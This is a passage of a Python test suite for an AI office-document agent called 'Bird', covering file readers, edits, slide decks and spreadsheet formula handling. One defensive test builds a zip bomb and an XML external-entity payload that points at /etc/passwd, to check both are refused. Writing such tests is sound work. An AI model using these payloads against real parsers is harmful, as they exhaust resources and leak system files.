    out_en, _ = officetools.grounded_answer(object(), "", ctx, "en")
    assert "verified by Bird by opening the file again" in out_en and "Not done:" in out_en and "Preserved:" in out_en


def test_the_claims_check_is_one_structured_call_and_tolerates_a_bad_answer(tmp_path):
    class Llm:
        def __init__(self, text):
            self.text, self.calls = text, []

        def generate(self, prompt, max_tokens, stop=None, **kw):
            self.calls.append((prompt, max_tokens, kw.get("extra")))
            return {"text": self.text}

    class A:
        tok = Tok()

    a = A()
    a.llm = Llm(' [2, 7, "x"]}')
    assert officetools.unsupported(a, "Un. Deux. Trois.", "REPORT") == [2]  # numbers outside the answer are ignored
    prompt, max_tokens, extra = a.llm.calls[0]
    assert "REPORT" in prompt and "2. Deux." in prompt and max_tokens == officetools.CHECK_TOKENS
    assert extra["temperature"] == 0
    a.llm = Llm("pas du json")
    assert officetools.unsupported(a, "Un. Deux.", "REPORT") is None
    assert officetools.unsupported(a, "", "REPORT") == []


def test_a_whole_turn_reads_edits_and_answers_from_the_report(tmp_path, monkeypatch):
    (tmp_path / "rapport.docx").write_bytes(docx_bytes())
    monkeypatch.setattr(officetools, "unsupported", lambda agent, content, said, deadline=None: [2])
    agent, llm = agent_for([
        call("read_file", path="rapport.docx"),
        call("edit_office_file", path="rapport.docx",
             operations=[{"op": "replace_text", "find": "Acme", "replace": "Orion"}]),
        "C'est fait, Acme est remplacé par Orion. J'ai aussi ajouté un graphique.",
    ], tmp_path)  # fmt: skip
    run = agent.run("remplace Acme par Orion dans rapport.docx")
    assert [s.tool for s in run.steps] == ["read_file", "edit_office_file"] and not any(s.error for s in run.steps)
    assert "[p1] paragraph (Title): Rapport Acme 2026" in llm.prompts[1]  # the map the model read
    assert run.files == ["bird_out/rapport-v2.docx"]
    assert [w["type"] for w in run.widgets] == ["officeedit"]
    assert run.answer.startswith("**rapport-v2.docx** — version 2") and "graphique" not in run.answer
    assert "Acme est remplacé par Orion" in run.answer
    assert run.office_check == {"checked": True, "kept": 1, "removed": 1}


def test_the_card_passes_the_widget_builder_as_the_harness_made_it(tmp_path):
    from birds.web import widgets

    ctx = _edited_ctx(tmp_path)
    assert "officeedit" in widgets.HARNESS_CARDS
    card = ctx.widgets[0]
    assert card["file"] == "rapport-v2.docx" and card["name"] == "rapport.docx" and card["kind"] == "docx"
    assert card["kept"] and isinstance(card["changes"][0], dict)


# ---------------------------------------------------------------- make_slides: the look and the exact count


def test_make_slides_respects_the_count_asked_and_takes_a_theme_and_an_accent(tmp_path):
    from pptx import Presentation

    ctx = ctx_for(tmp_path)
    ctx.request = "une présentation de 8 diapos sur la cybersécurité"
    slides = [{"title": f"Point {i}", "bullets": ["Un fait utile", "Un second fait"]} for i in range(1, 8)]
    ctx.deck_options = {"total": 8, "theme": "night", "accent": "1D4ED8"}
    text = files_tool.make_slides({"title": "Cybersécurité", "subtitle": "Les bons réflexes pour toute l'équipe", "slides": slides}, ctx)
    path = tmp_path / ctx.files[-1]
    assert len(Presentation(path).slides) == 8  # the title slide + 7: no agenda, no closing slide added
    assert "exactly the 8 slides asked" in text and "theme night" in text and "accent 1D4ED8" in text
    assert ctx.deck_options is None
    from birds.canvas import tokens
    from birds.harness import office

    assert {"corporate", "modern", "warm", "forest", "night"} <= set(office.THEMES)
    assert set(office.THEMES) == set(tokens.BASES)  # the one-off theme is gone
    # more slides than asked: refused with what to do, nothing written
    ctx.deck_options = {"total": 5}
    with pytest.raises(guard.ToolError) as e:
        files_tool.make_slides({"title": "Cybersécurité", "subtitle": "Les bons réflexes pour toute l'équipe", "slides": slides}, ctx)
    assert "Give 4 slides" in str(e.value)
    # without options: as before (the builder may add an agenda and a closing slide)
    text = files_tool.make_slides({"title": "Cybersécurité", "subtitle": "Les bons réflexes pour toute l'équipe", "slides": slides}, ctx)
    assert "exactly" not in text and len(Presentation(tmp_path / ctx.files[-1]).slides) >= 8


def test_the_agent_sees_the_decks_options_in_its_catalogue(tmp_path):
    ctx = ctx_for(tmp_path)
    ctx.office = None
    tools = agentfirst.adapt([t for t in __import__("birds.tools", fromlist=["x"]).PRODUCT_TOOLS
                              if t["function"]["name"] == "make_slides"], ctx)  # fmt: skip
    props = tools[0]["function"]["parameters"]["properties"]
    assert {"theme", "accent", "total"} <= set(props) and "night" in props["theme"]["enum"]


# ---------------------------------------------------------------- more file types read (tools/morefiles.py)


def _odf(kind: str, body: str) -> bytes:
    ns = ('xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
          'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" '
          'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
          'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0"')  # fmt: skip
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("mimetype", f"application/vnd.oasis.opendocument.{kind}")
        z.writestr("content.xml", f'<?xml version="1.0"?><office:document-content {ns}><office:body>{body}'
                                  "</office:body></office:document-content>")  # fmt: skip
    return out.getvalue()


def test_opendocument_rtf_epub_mail_and_archives_are_read(tmp_path):
    ctx = ctx_for(tmp_path)
    ctx.agent_first = False
    (tmp_path / "note.odt").write_bytes(_odf("text", '<office:text><text:h text:outline-level="1">Titre</text:h>'
                                                     "<text:p>Un paragraphe.</text:p></office:text>"))  # fmt: skip
    (tmp_path / "t.ods").write_bytes(_odf("spreadsheet", '<office:spreadsheet><table:table table:name="Feuil1">'
                                          "<table:table-row><table:table-cell><text:p>Mois</text:p></table:table-cell>"
                                          "<table:table-cell><text:p>12</text:p></table:table-cell></table:table-row>"
                                          "</table:table></office:spreadsheet>"))  # fmt: skip
    (tmp_path / "d.odp").write_bytes(_odf("presentation", '<office:presentation><draw:page draw:name="p1">'
                                          "<draw:frame><draw:text-box><text:p>Bonjour</text:p></draw:text-box>"
                                          "</draw:frame></draw:page></office:presentation>"))  # fmt: skip
    (tmp_path / "l.rtf").write_text(r"{\rtf1\ansi{\fonttbl{\f0 Arial;}}\f0 Bonjour \b le monde\b0\par Fin \'e9t\'e9.}",
                                    "latin-1")  # fmt: skip
    (tmp_path / "m.eml").write_text("From: a@example.org\nTo: b@example.org\nSubject: Devis\n"
                                    "Content-Type: text/plain; charset=utf-8\n\nVoici le devis.\n", "utf-8")  # fmt: skip
    book = io.BytesIO()
    with zipfile.ZipFile(book, "w") as z:
        z.writestr("mimetype", "application/epub+zip")
        z.writestr("OEBPS/ch1.xhtml", "<html><body><h1>Chapitre 1</h1><p>Il était une fois.</p>"
                                      "<script>x()</script></body></html>")  # fmt: skip
    (tmp_path / "b.epub").write_bytes(book.getvalue())
    arc = io.BytesIO()
    with zipfile.ZipFile(arc, "w") as z:
        z.writestr("src/app.py", "print(1)")
        z.writestr("README.md", "# x")
    (tmp_path / "a.zip").write_bytes(arc.getvalue())
    (tmp_path / "Main.java").write_text("class Main {}", "utf-8")
    read = lambda n: files_tool.read_file({"path": n}, ctx)  # noqa: E731
    assert "Titre" in read("note.odt") and "Un paragraphe." in read("note.odt")
    assert "Mois" in read("t.ods") and "12" in read("t.ods") and "Feuil1" in read("t.ods")
    assert "Bonjour" in read("d.odp")
    assert "Bonjour le monde" in read("l.rtf") and "Fin été." in read("l.rtf") and "fonttbl" not in read("l.rtf")
    assert "Devis" in read("m.eml") and "Voici le devis." in read("m.eml") and "a@example.org" in read("m.eml")
    assert "Chapitre 1" in read("b.epub") and "Il était une fois." in read("b.epub") and "x()" not in read("b.epub")
    listing = read("a.zip")
    assert "src/app.py" in listing and "README.md" in listing and "print(1)" not in listing  # a listing, never opened
    assert read("Main.java") == "class Main {}" or "class Main {}" in read("Main.java")
    with pytest.raises(guard.ToolError):
        (tmp_path / "x.xls").write_bytes(b"\xd0\xcf\x11\xe0")
        read("x.xls")  # still said plainly: not readable here


def test_a_zip_bomb_and_a_hostile_xml_are_refused(tmp_path):
    ctx = ctx_for(tmp_path)
    ctx.agent_first = False
    bomb = io.BytesIO()
    with zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("mimetype", "application/vnd.oasis.opendocument.text")
        z.writestr("content.xml", b"<a>" + b"A" * (80 * 1024 * 1024) + b"</a>")
    (tmp_path / "bomb.odt").write_bytes(bomb.getvalue())
    assert len(bomb.getvalue()) < 1024 * 1024
    with pytest.raises(guard.ToolError):
        files_tool.read_file({"path": "bomb.odt"}, ctx)
    evil = ('<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]>'
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0"><office:body><office:text>'
            "<text:p>avant &x; après</text:p></office:text></office:body></office:document-content>")  # fmt: skip
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("content.xml", evil)
    (tmp_path / "evil.odt").write_bytes(out.getvalue())
    try:
        text = files_tool.read_file({"path": "evil.odt"}, ctx)
    except guard.ToolError:
        text = ""
    assert "root:" not in text  # the entity is never resolved
    assert set(morefiles.READERS) == {".odt", ".ods", ".odp", ".rtf", ".epub", ".eml", ".zip"}


# ---------------------------------------------------------------- the workbook planner: A1, refusals fed back, hand-over


def wb_state(tmp_path) -> State:
    (tmp_path / "ventes.xlsx").write_bytes(xlsx_bytes())
    return State(open_book(tmp_path / "ventes.xlsx", "ventes.xlsx"))


def test_r1c1_formulas_are_rewritten_in_a1_for_their_cell():
    assert F.has_r1c1("=RC[-2]-RC[-1]") and not F.has_r1c1("=B2-C2") and not F.has_r1c1("=RC12+1")
    assert not F.has_r1c1('=IF(A1="RC[-1]",1,2)')
    assert F.from_r1c1("=RC[-2]-RC[-1]", 2, 4) == "=B2-C2"
    assert F.from_r1c1("=SUM(R[-4]C:R[-1]C)", 6, 2) == "=SUM(B2:B5)"
    assert F.from_r1c1("=VLOOKUP(RC[-4],Prix!R2C1:R4C2,2,FALSE)", 4, 7) == "=VLOOKUP(C4,Prix!$A$2:$B$4,2,FALSE)"
    assert F.r1c1(F.from_r1c1("=RC[-2]*RC[-1]", 9, 5), 9, 5) == "=RC[-2]*RC[-1]"
    with pytest.raises(ValueError):
        F.from_r1c1("=RC[-9]", 2, 2)


def test_the_planner_map_shows_a1_to_the_agent_profile_and_r1c1_to_the_trained_prompts(tmp_path):
    from openpyxl import load_workbook

    wb = load_workbook(io.BytesIO(xlsx_bytes()))
    ws = wb["Ventes"]
    ws["D1"] = "Marge"
    for r in range(2, 6):
        ws[f"D{r}"] = f"=B{r}-C{r}"
    wb.save(tmp_path / "v.xlsx")
    st = State(open_book(tmp_path / "v.xlsx", "v.xlsx"))
    assert "formule =RC[-2]-RC[-1]" in map_text(st.map)  # the default: as the trained examples were built
    a1 = map_text(st.map, a1=True)
    assert "formule =B2-C2 en ligne 2" in a1 and "RC[" not in a1
    assert "formula =B2-C2 in row 2" in map_text(st.map, lang="en", a1=True)
    plain = P.messages(map_text(st.map), "x")[0]["content"]
    agent = P.messages(map_text(st.map, a1=True), "x", agent=True)[0]["content"]
    assert "RC[-2]*RC[-1]" in plain and "agent =" not in plain
    assert "RC[" not in agent and "=D4*E4 en ligne 4" in agent and '"intent":"agent"' in agent
    assert "agent" not in P.schema(st, [])["properties"]["intent"]["enum"]
    assert "agent" in P.schema(st, [], agent=True)["properties"]["intent"]["enum"]


def test_a_patch_written_in_r1c1_is_applied_in_a1(tmp_path):
    st = wb_state(tmp_path)
    obj = {"intent": "edit", "patch": {"ops": [
        {"op": "add_column", "region": st.map.main_region().id, "header": "Marge", "formula": "=RC[-2]-RC[-1]"}]}}
    assert P.a1_formulas(st, obj) and obj["patch"]["ops"][0]["formula"] == "=B2-C2"
    plan, why = P.check(st, obj)
    assert not why and P.dry_run(st, plan) == ""
    llm = Scripted([json.dumps({"intent": "edit", "patch": {"ops": [
        {"op": "add_column", "region": st.map.main_region().id, "header": "Marge", "formula": "=RC[-2]-RC[-1]"}]}})])
    got = P.decide(llm, Tok(), wb_state(tmp_path), "ajoute une colonne marge", [], structured="json")
    assert got.source == "model" and got.meta.get("r1c1") is True
    assert got.plan["patch"]["ops"][0]["formula"] == "=B2-C2"


def test_a_patch_that_does_not_apply_goes_back_to_the_model_with_the_reason(tmp_path):
    st = wb_state(tmp_path)
    region = st.map.main_region().id
    twice = {"intent": "edit", "patch": {"ops": [
        {"op": "add_column", "region": region, "header": "Marge", "formula": "=B2-C2"},
        {"op": "add_column", "region": region, "header": "Marge", "formula": "=B2-C2"}]}}  # fmt: skip
    plan, why = P.check(st, twice)
    assert not why  # each operation is valid on its own…
    assert "does not apply" in P.dry_run(st, plan)  # …the rehearsal on a copy says what apply would refuse
    assert "Marge" not in map_text(st.map)  # the workbook itself is untouched
    good = {"intent": "edit", "patch": {"ops": [twice["patch"]["ops"][0]]}}
    llm = Scripted([json.dumps(twice), json.dumps(good)])
    got = P.decide(llm, Tok(), st, "ajoute une colonne marge", [], structured="json")
    assert got.source == "model" and got.meta["rounds"] == 2 and "does not apply" in got.meta["refused"]
    assert "Bird n'a pas pu exécuter ce plan" in llm.prompts[1] and len(got.plan["patch"]["ops"]) == 1


def test_the_workbook_turn_is_handed_to_the_agent_when_the_typed_plan_cannot_do_it(tmp_path, monkeypatch):
    (tmp_path / "ventes.xlsx").write_bytes(xlsx_bytes())
    ask = "ajoute une colonne marge = ventes - coûts, une ligne de total et un graphique des ventes par mois"
    bad = json.dumps({"intent": "edit", "patch": {"ops": [{"op": "set_formula", "range": "Nope!A1", "formula": "=1"}]}})
    prep = lambda texts: wb_hooks.prepare(tmp_path, ["ventes.xlsx"], ask, llm=Scripted(texts), tok=Tok(),  # noqa: E731
                                          mode="hybrid", structured="json")  # fmt: skip
    # not the agent profile (the 4B): as before, never a hand-over
    monkeypatch.setattr(wb_hooks, "agent_profile", lambda llm: False)
    got = prep([bad, bad])
    assert not isinstance(got, Exception)
    # the agent profile: a plan refused twice is not replaced by the rules' guess
    monkeypatch.setattr(wb_hooks, "agent_profile", lambda llm: True)
    with pytest.raises(wb_hooks.ToAgent) as e:
        prep([bad, bad])
    assert "invalid patch" in e.value.why
    # the planner says itself that the request is beyond its operations
    with pytest.raises(wb_hooks.ToAgent) as e:
        prep([json.dumps({"intent": "agent"})])
    assert e.value.why == "the planner handed over"
    # a model plan that applies stays the workbook module's turn
    region = "Ventes!A1:C5"
    ok = json.dumps({"intent": "edit", "patch": {"ops": [
        {"op": "add_column", "region": region, "header": "Marge", "formula": "=B2-C2"}]}})
    got = prep([ok])
    assert isinstance(got, wb_hooks.WbPrep) and got.card["patch"]["applied"]
    # the caller (analysis.hooks.prepare) turns the hand-over into « no data preparation »: the agent loop's turn
    from birds.harness.analysis import hooks as data_hooks

    assert data_hooks.prepare(tmp_path, ["ventes.xlsx"], ask, "fr", llm=Scripted([bad, bad]), tok=Tok(), mode="hybrid",
                              structured="json") is None  # fmt: skip


def test_the_agent_profile_is_the_models_and_can_be_switched_off(monkeypatch):
    from birds.harness.models import BIRD_35B_FAST, BIRD_S_4B

    class Llm:
        def __init__(self, spec):
            self.model_spec = spec

    assert wb_hooks.agent_profile(Llm(BIRD_35B_FAST)) is True
    assert wb_hooks.agent_profile(Llm(BIRD_S_4B)) is False and wb_hooks.agent_profile(object()) is False
    monkeypatch.setenv("BIRD_WORKBOOK_HANDOVER", "0")
    assert wb_hooks.agent_profile(Llm(BIRD_35B_FAST)) is False
    monkeypatch.delenv("BIRD_WORKBOOK_HANDOVER")
    monkeypatch.setenv("BIRD_AGENT_FIRST", "0")
    assert wb_hooks.agent_profile(Llm(BIRD_35B_FAST)) is False


def test_the_planner_budget_can_only_be_raised_by_the_environment(monkeypatch):
    assert P._env_number("BIRD_WORKBOOK_PLAN_S", 4.0) == 4.0
    monkeypatch.setenv("BIRD_WORKBOOK_PLAN_S", "45")
    assert P._env_number("BIRD_WORKBOOK_PLAN_S", 4.0) == 45.0
    monkeypatch.setenv("BIRD_WORKBOOK_PLAN_S", "1")
    assert P._env_number("BIRD_WORKBOOK_PLAN_S", 4.0) == 4.0
    monkeypatch.setenv("BIRD_WORKBOOK_PLAN_S", "vite")
    assert P._env_number("BIRD_WORKBOOK_PLAN_S", 4.0) == 4.0


# ---------------------------------------------------------------- a compound canvas edit never drops a step


DECK = {"kind": "deck", "title": "Plan", "theme": "corporate", "blocks": [
    {"id": "b1", "type": "slide", "title": "Marché", "layout": "bullets", "body": [{"type": "bullets", "items": ["a", "b"]}]},
    {"id": "b2", "type": "slide", "title": "Budget", "layout": "bullets", "body": [{"type": "bullets", "items": ["c", "d"]}]},
    {"id": "b3", "type": "slide", "title": "Annexe", "layout": "bullets", "body": [{"type": "bullets", "items": ["e", "f"]}]},
]}  # fmt: skip


def _decide(step, doc):
    if "supprime" in step:
        return intent.Decided({"action": "delete", "target": "b3", "after": "", "component": "", "layout": "",
                               "style": {}, "what": ""}, "model", [], {})  # fmt: skip
    if "colonnes" in step:
        return intent.Decided({"action": "relayout", "target": "b1", "after": "", "component": "",
                               "layout": "columns", "style": {}, "what": ""}, "model", [], {})  # fmt: skip
    return intent.Decided({"action": "other", "target": "b2", "after": "", "component": "", "layout": "", "style": {},
                           "what": ""}, "model", [], {})  # fmt: skip


def test_a_step_only_the_model_can_write_sends_the_whole_request_to_its_edit_turn():
    e = intent.plan("supprime la dernière diapo et mets le tableau à jour avec 3 lignes de plus", DECK, "fr", None,
                    _decide)  # fmt: skip
    # before: Edit(ops=[delete b3]) and the second change dropped without a word
    assert e is not None and e.ops == [] and not e.said
    assert "plusieurs changements" in e.hint and "CHACUN" in e.hint
    en = intent.plan("supprime la dernière diapo et mets le tableau à jour avec 3 lignes de plus", DECK, "en", None,
                     _decide)  # fmt: skip
    assert "several changes" in en.hint
    # one step, done by code: unchanged
    one = intent.plan("supprime la dernière diapo", DECK, "fr", None, _decide)
    assert one.ops and one.ops[0]["op"] == "delete" and not one.hint


def test_a_code_only_step_is_applied_and_what_is_left_is_said_with_a_chip():
    e = intent.plan("mets la diapo 1 en deux colonnes et change le texte du budget", DECK, "fr", None, _decide)
    assert e.ops and e.ops[0]["op"] == "layout"  # a layout is code's own work: applied
    assert "Pas encore fait dans cette version : « change le texte du budget »." in e.said
    assert e.chips[0]["prompt"] == "change le texte du budget" and len(e.chips) <= 3
    en = intent.plan("mets la diapo 1 en deux colonnes et change le texte du budget", DECK, "en", None, _decide)
    assert "Not done yet in this version: « change le texte du budget »." in en.said


# ---------------------------------------------------------------- live measures of 11/12/2026 (documents-2026-12-11.md)


def test_the_agent_profile_follows_the_system_in_force_not_the_registry(monkeypatch):
    from birds.harness.models import BIRD_35B_FAST

    class Llm:
        model_spec = BIRD_35B_FAST

    assert wb_hooks.agent_profile(Llm()) is True
    monkeypatch.setenv(BIRD_35B_FAST.env_system, "guided")  # « Guidé » chosen for this model: no hand-over to a loop
    assert wb_hooks.agent_profile(Llm()) is False


def test_a_deck_sent_back_is_not_swapped_for_a_document(tmp_path):
    from birds.harness.tools import deckcheck

    ctx = Context(config=Config(workspace=tmp_path, audit_file=None), http=None, lang="fr")
    deckcheck.no_other_file(ctx, "make_document")  # no deck pending: nothing to say
    ctx.deck_rounds = 1
    with pytest.raises(guard.ToolError, match="make_slides again"):
        deckcheck.no_other_file(ctx, "make_document")
    deckcheck.no_other_file(ctx, "make_document")  # said once: the model's second choice is its own
    ctx.deck_swap_told, ctx.deck_built = False, True
    deckcheck.no_other_file(ctx, "make_document")  # the deck exists: a document beside it is a second deliverable


def test_the_encyclopedia_card_is_material_when_the_turn_made_a_deliverable():
    from datetime import UTC, datetime
    from types import SimpleNamespace

    from birds.web.widgets import build_widgets

    card = {"type": "entity", "v": 1, "title": "Tour Eiffel", "name": "Tour Eiffel", "extract": "x", "facts": []}
    look = SimpleNamespace(tool="lookup_entity", info={"widget": card}, error=None)
    made = SimpleNamespace(tool="make_slides", info={}, error=None)
    refused = SimpleNamespace(tool="make_slides", info={}, error="the deck is not ready")
    now = datetime(2026, 12, 11, tzinfo=UTC)
    assert [w["type"] for w in build_widgets([look], "", "fr", now, b"k")] == ["entity"]
    assert [w["type"] for w in build_widgets([look, refused], "", "fr", now, b"k")] == ["entity"]
    assert build_widgets([look, refused, made], "", "fr", now, b"k") == []


def test_a_chart_added_to_a_workbook_is_a_change_and_a_sheet_id_may_carry_its_bang():
    from openpyxl import Workbook, load_workbook

    wb = Workbook()
    ws = wb.active
    ws.title = "Ventes"
    for r in (["Mois", "CA"], ["Janvier", 10], ["Février", 12]):
        ws.append(r)
    buf = io.BytesIO()
    wb.save(buf)
    after, log = officemap.apply(buf.getvalue(), "v.xlsx", [
        {"op": "add_sheet", "id": "Synthèse! "}, {"op": "set_value", "id": "Synthèse!A1", "value": "=SUM(Ventes!B2:B3)"}])
    assert not [x for x in log if x.startswith("refused")]
    assert load_workbook(io.BytesIO(after)).sheetnames == ["Ventes", "Synthèse"]
    charted, log = officemap.apply(after, "v.xlsx", [{"op": "add_chart", "id": "Synthèse!C2", "chart": "pie",
                                                      "values": "Ventes!B1:B3"}])
    rep = officemap.report(after, charted, "v.xlsx", log)
    assert rep["same"] is False and rep["counts"]["added"] == 1 and rep["changes"][-1]["type"] == "chart"
    assert "graphique" in officetools.change_lines(rep, "fr", 10)[-1]


def test_the_models_copy_of_the_report_is_not_said_twice_and_a_delivered_version_is_a_file():
    from birds.harness.agent import _made_file

    said = ("**plan-v3.pptx** — version 3, vérifiée par Bird en rouvrant le fichier :\n- diapo 7 — suppression\n\n"
            "Conservé : 6 diapos.\n\nLe reste est inchangé.")
    assert officetools._without_copy(said) == "Le reste est inchangé."
    assert officetools._without_copy("J'ai mis le titre à jour.") == "J'ai mis le titre à jour."
    from types import SimpleNamespace

    run = SimpleNamespace(steps=[])
    assert not _made_file(run, SimpleNamespace(drafts=[], office_reports=[{"delivered": False}]))
    assert _made_file(run, SimpleNamespace(drafts=[], office_reports=[{"delivered": True}]))


def test_a_deliverable_asked_is_hinted_unless_the_conversation_holds_an_office_file():
    allowed = {"make_slides", "make_document", "make_sheet", "lookup_entity", "web_search"}
    assert agentfirst.hint("Fais une présentation sur la tour Eiffel", False, "fr", allowed)[1] == ["make_slides"]
    assert agentfirst.hint("ajoute une diapo sur les risques", False, "fr", allowed, office=True)[1] == []
    assert agentfirst.hint("quelle est la hauteur de la tour Eiffel ?", False, "fr", allowed)[1] == []


def test_the_agent_loop_gets_the_workbook_as_the_person_sees_it(tmp_path):
    """Turn 1's patch lives in the browser's log; the loop's office tools open the file on disk."""
    from openpyxl import Workbook, load_workbook

    wb = Workbook()
    wb.active.title = "Ventes"
    for r in (["Mois", "CA"], ["Janvier", 10], ["Février", 12]):
        wb.active.append(r)
    path = tmp_path / "ventes.xlsx"
    wb.save(path)
    patch = {"title": "Total", "ops": [{"op": "set_formula", "range": "Ventes!B4", "formula": "=SUM(B2:B3)"}]}
    st, err = wb_hooks.load(path, "ventes.xlsx", [patch], "fr")
    assert not err and st.history
    wb_hooks._as_seen(path, st)
    assert load_workbook(path)["Ventes"]["B4"].value == "=SUM(B2:B3)"
    assert wb_hooks._newer_version(tmp_path, "ventes.xlsx") is False
    (tmp_path / "ventes-v2.xlsx").write_bytes(path.read_bytes())
    assert wb_hooks._newer_version(tmp_path, "ventes.xlsx") is True
    assert not wb_hooks._newer_version(tmp_path, "ventes-v2.xlsx")


def test_user_chart_move_survives_the_next_agent_edit_on_a_delivered_file(tmp_path, monkeypatch):
    from openpyxl import load_workbook
    from openpyxl.chart import BarChart, Reference

    from birds.harness.analysis import hooks

    path = tmp_path / "ventes-v2.xlsx"
    wb = load_workbook(io.BytesIO(xlsx_bytes()))
    chart = BarChart()
    chart.add_data(Reference(wb.active, min_col=2, min_row=1, max_row=5), titles_from_data=True)
    wb.active.add_chart(chart, "E1")
    wb.save(path)
    move = {"op": "move_chart", "sheet": "Ventes", "index": 0, "from": "E1", "at": "H13"}
    monkeypatch.setattr(wb_hooks, "agent_profile", lambda llm: True)
    llm = Scripted([json.dumps({"intent": "agent"})])
    assert hooks.prepare(tmp_path, [path.name], "Ajoute aussi un total", llm=llm, tok=Tok(), mode="hybrid",
                         patches={path.name: [{"ops": [move]}]}, structured="json") is None
    assert llm.prompts  # v2 is the active version, not an outdated attachment
    ctx = ctx_for(tmp_path)
    officetools.edit(None, {"path": "ventes.xlsx", "operations": [
        {"op": "set_value", "id": "Ventes!B6", "value": "=SUM(B2:B5)"}]}, RunStub(), ctx)
    ws = load_workbook(tmp_path / "bird_out" / "ventes-v4.xlsx").active
    assert ws["B6"].value == "=SUM(B2:B5)"
    (chart,) = ws._charts
    assert (chart.anchor._from.row, chart.anchor._from.col) == (12, 7)


def test_french_agent_formula_recalculates_the_chart_after_manual_edits(tmp_path):
    from openpyxl import Workbook, load_workbook
    from openpyxl.chart import BarChart, Reference

    wb = Workbook()
    ws = wb.active
    ws.title = "Énergie"
    ws.append(["Trimestre", "Énergie (MWh)", "Prix (€/MWh)", "Dépense (€)", "HT (€)"])
    for r, (amount, price) in enumerate([(10, 25), (15, 40), (20, 25), (8, 50)], 2):
        ws.append([f"T{r-1}", amount, price, f"=B{r}*C{r}"])
        ws[f"B{r}"].number_format = '0.00" MWh"'
    chart = BarChart()
    chart.add_data(Reference(ws, min_col=4, max_col=5, min_row=1, max_row=5), titles_from_data=True)
    chart.set_categories(Reference(ws, min_col=1, min_row=2, max_row=5))
    ws.add_chart(chart, "A14")
    path = tmp_path / "bilan.xlsx"
    wb.save(path)
    state, err = wb_hooks.load(path, path.name, [{"ops": [
        {"op": "set_values", "range": "Énergie!B5", "values": [[11]]},
        {"op": "set_values", "range": "Énergie!E1", "values": [["TTC (€)"]]},
        {"op": "move_chart", "sheet": "Énergie", "index": 0, "from": "A14", "at": "A8"},
    ]}], "fr")
    assert not err and state.history
    wb_hooks._as_seen(path, state)
    manual = path.read_bytes()
    ctx = ctx_for(tmp_path)
    officetools.edit(None, {"path": path.name, "base_revision": map_revision(ctx_for(tmp_path), path.name), "operations": [
        {"op": "set_value", "id": "Énergie!E2:E5", "value": "=SI(B2>10,5;D2*1,2;D2)"},
        {"op": "add_rows", "id": "Énergie!", "rows": [["Total", None, None, "=SOMME(D2:D5)", "=SOMME(E2:E5)"]]},
    ]}, RunStub(), ctx)
    assert path.read_bytes() == manual
    out = tmp_path / ctx.files[-1]
    ws = load_workbook(out).active
    assert ws["B5"].value == 11 and ws["B5"].number_format == '0.00" MWh"'
    assert ws["E5"].value == "=IF(B5>10.5,D5*1.2,D5)"
    assert ws["E6"].value == "=SUM(E2:E5)"
    values = load_workbook(out, data_only=True).active
    assert [values[f"E{i}"].value for i in range(2, 7)] == [250, 720, 600, 660, 2230]
    chart, = ws._charts
    assert (chart.anchor._from.row, chart.anchor._from.col) == (7, 0)
    assert chart.series[1].tx.strRef.strCache.pt[0].v == "TTC (€)"
    assert [p.v for p in chart.series[1].val.numRef.numCache.pt] == [250, 720, 600, 660]


@pytest.mark.parametrize("formula,stored", [
    ("=SIERREUR(ARRONDI(B12*1,25;2);0)", "=IFERROR(ROUND(B12*1.25,2),0)"),
    ("=ARRONDI(B2*1,2)", "=ROUND(B2*1,2)"),
    ("=PLAFOND(7,2)+PLANCHER(5,3)", "=CEILING(7,2)+FLOOR(5,3)"),
    ("=SI(B2>10,1,0)", "=IF(B2>10,1,0)"),
    ("=SOMME(1 234,56;2 345,67)", "=SUM(1234.56,2345.67)"),
    ("=B12*0,85", "=B12*0.85"),
    ("=SI(B12>9,12E+3;1,23E-4;0)", "=IF(B12>9.12E+3,1.23E-4,0)"),
    ("=SI(B2>1\u202f234,50;1\u00a0000;0)", "=IF(B2>1234.50,1000,0)"),
    ("=SI(DATE(2026;12;31)>A2;VRAI;FAUX)", "=IF(DATE(2026,12,31)>A2,TRUE,FALSE)"),
    ("=SI(B12>1,2;DATE(2026,12,31);0)", "=IF(B12>1.2,DATE(2026,12,31),0)"),
    ('=SI(B12>1;"TTC; 1,5 €";"HT")', '=IF(B12>1,"TTC; 1,5 €","HT")'),
    ("=SOMME('L''équipe; 1,5'!B2:B12;T1[Prix; 1,2 €])", "=SUM('L''équipe; 1,5'!B2:B12,T1[Prix; 1,2 €])"),
    ("=SOMME(B12,3)", "=SUM(B12,3)"),
    ("=SUM(1,234)", "=SUM(1,234)"),
    ("=SUM({1,2;3,4},100)", "=SUM({1,2;3,4},100)"),
    ("=IF(B12>1.5,1500,1000)", "=IF(B12>1.5,1500,1000)"),
])
def test_agent_and_workbook_store_the_same_formula(formula, stored):
    assert officemap.formula_problem(formula) == (stored, "")
    assert F.to_store(formula) == stored


def test_analysis_and_read_file_use_the_same_changed_attachment(tmp_path):
    from birds.harness.analysis import hooks

    folder = tmp_path / "pieces-jointes"
    folder.mkdir()
    name = "ventes.xlsx"
    original = xlsx_bytes()
    (folder / name).write_bytes(original)
    (folder / "other.xlsx").write_bytes(original)
    patch = {"ops": [{"op": "set_values", "range": "Ventes!B2", "values": [[8654]]}]}
    prep = hooks.prepare(tmp_path, ["pieces-jointes/" + name, "pieces-jointes/other.xlsx"], "Bonjour",
                         patches={name: [patch], "other.xlsx": [patch]})
    assert "8654" in str(prep.frame.col("Ventes").values)
    assert "8654" in files_tool.read_file({"path": name}, ctx_for(tmp_path))
    assert (folder / "other.xlsx").read_bytes() == original


@pytest.mark.parametrize("failure", ["newer", "bad_patch", "shadow", "export"])
def test_never_overwrite_an_ambiguous_or_partly_replayed_workbook(tmp_path, monkeypatch, failure):
    from birds.harness.analysis import hooks
    from birds.harness.workbook import export

    path = tmp_path / "ventes-v2.xlsx"
    original = xlsx_bytes()
    path.write_bytes(original)
    patches = [{"ops": [{"op": "set_values", "range": "Ventes!B2", "values": [[45]]}]}]
